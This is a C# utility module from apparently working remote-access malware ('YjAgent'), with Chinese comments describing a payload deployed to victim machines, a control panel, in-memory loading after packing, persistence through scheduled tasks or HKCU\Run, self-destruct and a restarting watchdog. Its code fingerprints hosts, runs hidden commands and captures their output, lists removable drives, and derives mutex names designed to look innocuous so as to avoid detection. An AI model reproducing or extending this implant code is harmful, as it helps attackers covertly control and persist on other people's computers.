// 自动拆分自 YjAgent.cs（1.0.7）：工具函数
using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Net;
using System.Net.Sockets;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using Microsoft.Win32;

namespace Yj
{
    public static class Util
    {
        [DllImport("kernel32.dll", CharSet = CharSet.Auto, SetLastError = true)]
        static extern uint GetDriveType(string root);

        public static string UserName()
        {
            try { return Environment.UserDomainName + "\\" + Environment.UserName; }
            catch (Exception) { return Environment.UserName; }
        }

        static byte[] _hostUid;

        /// <summary>
        /// 这台机器的指纹，16 字节，握手 HELLO 里带上，用来和同一个 NAT
        /// 后面的另一台机器区分开。
        ///
        /// 为什么需要：会话键是 build_id 派生的，同一份载荷投到两台机器上
        /// 算出来一模一样。两台机器若在同一个 NAT 出口后面（同一个办公室、
        /// 同一个 4G 基站），连来源 IP 都一样，服务端只能把它们并成一条
        /// 会话，然后两台来回抢通道，面板上永远只剩一台。
        ///
        /// 原料选 MachineGuid：装机时由内核生成、只读、每台机器唯一，
        /// 读它不落盘不留痕（HKLM 下早就有的键，不是我们新建的）。
        /// 拌上当前用户 SID：同一台机器上管理员跑的和普通用户跑的是两个
        /// 独立会话，不拌的话两者撞成一条，命令结果串台。
        ///
        /// 结果缓存：每次重连都要算，注册表读一次就够，运行期不会变。
        /// </summary>
        public static byte[] HostUid()
        {
            if (_hostUid != null) return _hostUid;
            byte[] raw = null;
            try
            {
                using (var k = Microsoft.Win32.RegistryKey.OpenBaseKey(
                           Microsoft.Win32.RegistryHive.LocalMachine,
                           Microsoft.Win32.RegistryView.Registry64)
                       .OpenSubKey(@"SOFTWARE\Microsoft\Cryptography", false))
                {
                    if (k != null)
                    {
                        object v = k.GetValue("MachineGuid");
                        if (v != null) raw = Encoding.UTF8.GetBytes(v.ToString());
                    }
                }
            }
            catch (Exception) { }
            if (raw == null || raw.Length == 0)
            {
                // 注册表被裁过（某些精简版镜像）就退到网卡 MAC。
                // MAC 能被改、虚拟机能克隆，但比「没有」强：至少同机重启一致。
                try
                {
                    foreach (var ni in System.Net.NetworkInformation.NetworkInterface.GetAllNetworkInterfaces())
                    {
                        var mac = ni.GetPhysicalAddress();
                        if (mac != null && mac.GetAddressBytes().Length == 6)
                        {
                            raw = Encoding.UTF8.GetBytes("mac:" + mac.ToString());
                            break;
                        }
                    }
                }
                catch (Exception) { }
            }
            byte[] sid = Encoding.UTF8.GetBytes(UserSid());
            if (raw == null) raw = new byte[0];
            byte[] h = Crypt.Sha256(Crypt.Cat(ProtoGen.HOST_UID_PREFIX,
                                              new byte[] { (byte)'|' },
                                              raw, Encoding.UTF8.GetBytes("|"), sid));
            var uid = new byte[16];
            Array.Copy(h, uid, 16);
            _hostUid = uid;
            return uid;
        }

        /// <summary>当前进程用户的 SID 字符串，拿不到就返回用户名。</summary>
        public static string UserSid()
        {
            try
            {
                var id = System.Security.Principal.WindowsIdentity.GetCurrent();
                if (id != null && id.User != null) return id.User.Value;
            }
            catch (Exception) { }
            return UserName();
        }

        /// <summary>HostUid 的 hex 形式，进 REGISTER 包用。</summary>
        public static string HostUidHex()
        {
            byte[] u = HostUid();
            var sb = new StringBuilder(32);
            for (int i = 0; i < u.Length; i++) sb.Append(u[i].ToString("x2"));
            return sb.ToString();
        }

        public static string PrimaryIp()
        {
            try
            {
                using (var s = new Socket(AddressFamily.InterNetwork, SocketType.Dgram, 0))
                {
                    s.Connect("8.8.8.8", 65530);
                    return ((IPEndPoint)s.LocalEndPoint).Address.ToString();
                }
            }
            catch (Exception) { return ""; }
        }

        public static bool IsAdmin()
        {
            // 不抛异常、不弹 UAC：只读当前令牌的提权状态。
            // 用于 persist 的 auto 择优，有管理员就上计划任务，没有就退 HKCU\Run。
            try
            {
                var id = System.Security.Principal.WindowsIdentity.GetCurrent();
                var p = new System.Security.Principal.WindowsPrincipal(id);
                return p.IsInRole(System.Security.Principal.WindowsBuiltInRole.Administrator);
            }
            catch (Exception) { return false; }
        }

        public static string RunCapture(string exe, string args, int timeoutMs)
        {
            try
            {
                var psi = new ProcessStartInfo(exe, args);
                psi.UseShellExecute = false;
                psi.RedirectStandardOutput = true;
                psi.RedirectStandardError = true;
                psi.CreateNoWindow = true;
                psi.StandardOutputEncoding = Encoding.GetEncoding(936);
                psi.StandardErrorEncoding = Encoding.GetEncoding(936);
                using (var p = Process.Start(psi))
                {
                    // 两个管道必须并发读。
                    //
                    // 先 ReadToEnd(stdout) 再 ReadToEnd(stderr) 会互等：子进程
                    // 写满 64KB 的 stderr 缓冲后阻塞在自己的写操作上，父进程正
                    // 等 stdout 的 EOF，命令永久挂死。而且 WaitForExit(timeout)
                    // 在 ReadToEnd 之后，根本走不到，超时保护形同虚设。
                    // 典型受害者：编译器警告、git 进度输出、往 stderr 刷日志。
                    string o = "", e = "";
                    var to = Evasion.Bg(delegate () { try { o = p.StandardOutput.ReadToEnd(); } catch (Exception) { } }, "yj-o");
                    var te = Evasion.Bg(delegate () { try { e = p.StandardError.ReadToEnd(); } catch (Exception) { } }, "yj-e");
                    to.Start(); te.Start();

                    bool exited = p.WaitForExit(timeoutMs);
                    if (!exited)
                    {
                        try { p.Kill(); } catch (Exception) { }
                        // 杀完再等一小会儿，让两个读线程收尾
                        try { p.WaitForExit(2000); } catch (Exception) { }
                    }
                    // 进程已退出，管道会关闭，读线程随即结束；给它们一点时间
                    to.Join(3000); te.Join(3000);
                    if (!exited) return (o + e) + "\n[命令超时，已强制结束]";
                    return o + e;
                }
            }
            catch (Exception ex) { return "执行失败: " + ex.Message; }
        }

        public static int RunExit(string exe, string args, int timeoutMs, out string output)
        {
            output = "";
            try
            {
                var psi = new ProcessStartInfo(exe, args);
                psi.UseShellExecute = false;
                psi.RedirectStandardOutput = true;
                psi.RedirectStandardError = true;
                psi.CreateNoWindow = true;
                psi.StandardOutputEncoding = Encoding.GetEncoding(936);
                psi.StandardErrorEncoding = Encoding.GetEncoding(936);
                using (var p = Process.Start(psi))
                {
                    string o = "", e = "";
                    var to = Evasion.Bg(delegate () { try { o = p.StandardOutput.ReadToEnd(); } catch (Exception) { } }, "yj-o");
                    var te = Evasion.Bg(delegate () { try { e = p.StandardError.ReadToEnd(); } catch (Exception) { } }, "yj-e");
                    to.Start(); te.Start();
                    bool exited = p.WaitForExit(timeoutMs);
                    if (!exited)
                    {
                        try { p.Kill(); } catch (Exception) { }
                        try { p.WaitForExit(2000); } catch (Exception) { }
                    }
                    to.Join(3000); te.Join(3000);
                    output = o + e;
                    if (!exited)
                    {
                        output += "\n[命令超时，已强制结束]";
                        return -1;
                    }
                    return p.ExitCode;
                }
            }
            catch (Exception ex)
            {
                output = "执行失败: " + ex.Message;
                return -1;
            }
        }

        public static List<string> RemovableRoots()
        {
            var list = new List<string>();
            try
            {
                foreach (string d in Directory.GetLogicalDrives())
                {
                    try { if (GetDriveType(d) == 2) list.Add(d); }
                    catch (Exception) { }
                }
            }
            catch (Exception) { }
            return list;
        }

        public static string SelfPath()
        {
            // 内存加载（Assembly.Load）的程序集没有磁盘位置，Location 返回空串
            // 而不是抛异常，加壳后整个植入体就是这种形态，所以必须先判空。
            // 否则 hide / persist / selfdestruct 全部拿到 "" 静默失效。
            try
            {
                string loc = System.Reflection.Assembly.GetExecutingAssembly().Location;
                if (!string.IsNullOrEmpty(loc) && loc.Length > 0) return loc;
            }
            catch (Exception) { }
            try { return Process.GetCurrentProcess().MainModule.FileName; }
            catch (Exception) { return ""; }
        }

        /// <summary>单实例互斥体名。由 build_id 派生，形似 GUID，不带家族前缀。</summary>
        public static string MutexName()
        {
            try
            {
                byte[] raw = System.Text.Encoding.UTF8.GetBytes("m" + Cfg.BuildIdB64);
                byte[] h = System.Security.Cryptography.SHA256.Create().ComputeHash(raw);
                var sb = new StringBuilder();
                for (int i = 0; i < 16; i++) sb.Append(h[i].ToString("x2"));
                string g = sb.ToString();
                return g.Substring(0, 8) + "-" + g.Substring(8, 4) + "-" +
                       g.Substring(12, 4) + "-" + g.Substring(16, 4) + "-" + g.Substring(20, 12);
            }
            catch (Exception) { return "m" + Cfg.BuildIdB64.GetHashCode().ToString("x8"); }
        }

        /// <summary>看门狗互斥体名：保证同一 build 只有一个看门狗在跑。</summary>
        public static string WdMutexName()
        {
            try
            {
                byte[] raw = System.Text.Encoding.UTF8.GetBytes("w" + Cfg.BuildIdB64);
                byte[] h = System.Security.Cryptography.SHA256.Create().ComputeHash(raw);
                var sb = new StringBuilder();
                for (int i = 0; i < 12; i++) sb.Append(h[i].ToString("x2"));
                string g = sb.ToString();
                return "Local\\" + g.Substring(0, 8) + "-" + g.Substring(8, 4) + "-" +
                       g.Substring(12, 4) + "-" + g.Substring(16, 4) + "-" + g.Substring(20, 4);
            }
            catch (Exception) { return "Local\\w" + Cfg.BuildIdB64.GetHashCode().ToString("x8"); }
        }

        /// <summary>看门狗停止信号名。kill / selfdestruct 用它让看门狗别再拉起主进程。</summary>
        public static string WdStopName()
        {
            try
            {
                byte[] raw = System.Text.Encoding.UTF8.GetBytes("s" + Cfg.BuildIdB64);
                byte[] h = System.Security.Cryptography.SHA256.Create().ComputeHash(raw);
                var sb = new StringBuilder();
                for (int i = 0; i < 12; i++) sb.Append(h[i].ToString("x2"));
                string g = sb.ToString();
                return "Local\\" + g.Substring(0, 8) + "-" + g.Substring(8, 4) + "-" +
                       g.Substring(12, 4) + "-" + g.Substring(16, 4) + "-" + g.Substring(20, 4);
            }
            catch (Exception) { return "Local\\s" + Cfg.BuildIdB64.GetHashCode().ToString("x8"); }
        }

        public static string JsonEscape(string s)
        {
            if (s == null) return "";
            var sb = new StringBuilder();
            foreach (char c in s)
            {
                switch (c)
                {
                    case '"': sb.Append("\\\""); break;
                    case '\\': sb.Append("\\\\"); break;
                    case '\n': sb.Append("\\n"); break;
                    case '\r': sb.Append("\\r"); break;
                    case '\t': sb.Append("\\t"); break;
                    default:
                        if (c < 0x20) sb.Append("\\u").Append(((int)c).ToString("x4"));
                        else sb.Append(c);
                        break;
                }
            }
            return sb.ToString();
        }

        public static string Hex(byte[] b)
        {
            var sb = new StringBuilder(b.Length * 2);
            foreach (byte x in b) sb.Append(x.ToString("x2"));
            return sb.ToString();
        }
    }
}
